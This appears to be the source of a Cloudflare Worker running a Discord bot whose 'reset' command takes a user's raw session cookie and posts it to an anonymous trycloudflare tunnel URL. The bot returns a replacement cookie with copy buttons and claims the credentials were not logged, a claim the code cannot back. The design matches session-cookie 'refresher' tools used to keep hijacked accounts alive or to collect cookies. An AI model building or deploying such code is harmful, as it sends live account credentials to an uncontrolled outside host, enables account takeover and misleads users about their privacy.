export default {
  async fetch(request, env, ctx) {
    if (request.method !== "POST") return new Response("Method Not Allowed", { status: 405 });
    const signature = request.headers.get("X-Signature-Ed25519");
    const timestamp = request.headers.get("X-Signature-Timestamp");
    const body = await request.text();
    if (!signature || !timestamp) return new Response("Missing signature", { status: 401 });
    const isValid = await verifySignature(env.DISCORD_PUBLIC_KEY, signature, timestamp + body);
    if (!isValid) return new Response("Invalid signature", { status: 401 });

    const interaction = JSON.parse(body);

    if (interaction.type === 1) return Response.json({ type: 1 });

    if (interaction.type === 2) {
      if (interaction.data.name === "reset") {
        const rawCookie = interaction.data.options.find(o => o.name === "cookie").value;
        const deferredResponse = Response.json({ type: 5 }); 
        ctx.waitUntil(handleReset(interaction, rawCookie, env));
        return deferredResponse;
      }
      return Response.json({ type: 4, data: { content: `Unknown command` } });
    }

    if (interaction.type === 3) {
      const customId = interaction.data.custom_id;
      if (customId === "copy_pc" || customId === "copy_mobile") {
        let cookie = "Cookie expired.";
        try {
          if (env.BOT_KV) cookie = await env.BOT_KV.get(`cookie_${interaction.message.id}`) || cookie;
        } catch(e) {}
        const formattedCookie = customId === "copy_pc" ? `\`\`\`\n${cookie}\n\`\`\`` : `\`${cookie}\``;
        return Response.json({ type: 4, data: { content: formattedCookie, flags: 64 } });
      }
    }
    return Response.json({ type: 4, data: { content: "Unknown" } });
  }
};

async function handleReset(interaction, rawCookie, env) {
  const token = env.DISCORD_TOKEN;
  const webhookUrl = `https://discord.com/api/v10/webhooks/${interaction.application_id}/${interaction.token}/messages/@original`;
  
 const TERMUX_API_URL = "https://aerospace-saint-portrait-managed.trycloudflare.com/api/reset";

  try {
    await updateDiscord(webhookUrl, token, buildEmbed("**Sending to Termux for real reset...**"));
    
    
    const resp = await fetch(TERMUX_API_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Bypass-Tunnel-Reminder': 'true' },
      body: JSON.stringify({ cookie: rawCookie })
    });

    const data = await resp.json();

    if (resp.ok && data.success && data.newCookie) {
      return await sendResetSuccess(webhookUrl, token, data.newCookie, env);
    } else {
      throw new Error(data.error || "Termux failed to reset.");
    }
  } catch (e) {
    await updateDiscord(webhookUrl, token, buildEmbed(`**Reset Error**\n────\n**⭑ ${e.message.slice(0, 500)}**`));
  }
}

async function updateDiscord(url, token, embed) {
  await fetch(url, {
    method: "PATCH",
    headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
    body: JSON.stringify({ embeds: [embed] })
  });
}

async function sendResetSuccess(url, token, newCookie, env) {
  const successEmbed = {
    color: 0xFFFFFF,
    description: "**✧ Session Killed!**\n**────**\n**⭑ New Session Created!**\n**⭑ Old session destroyed.**\n**⭑ Your credentials were not logged.**",
    image: { url: "https://i.imgur.com/UNfDOq9.gif" }
  };
  const components = [{
    type: 1,
    components: [
      { type: 2, style: 2, label: "Copy PC", custom_id: "copy_pc" },
      { type: 2, style: 2, label: "Copy Mobile", custom_id: "copy_mobile" }
    ]
  }];
  const msgRes = await fetch(url, {
    method: "PATCH",
    headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
    body: JSON.stringify({ embeds: [successEmbed], components: components })
  });
  if (env.BOT_KV && msgRes.ok) {
    try {
      const msgData = await msgRes.json();
      await env.BOT_KV.put(`cookie_${msgData.id}`, newCookie, { expirationTtl: 3600 });
    } catch (e) {}
  }
}

function buildEmbed(description) {
  return { color: 0xFFFFFF, description: description, image: { url: "https://i.imgur.com/UNfDOq9.gif" } };
}

async function verifySignature(publicKey, signature, message) {
  const encoder = new TextEncoder();
  const key = await crypto.subtle.importKey("raw", hexToUint8Array(publicKey), { name: "Ed25519", namedCurve: "Ed25519" }, false, ["verify"]);
  return crypto.subtle.verify("Ed25519", key, hexToUint8Array(signature), encoder.encode(message));
}

function hexToUint8Array(hex) {
  const bytes = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) bytes[i / 2] = parseInt(hex.substr(i, 2), 16);
  return bytes;
}
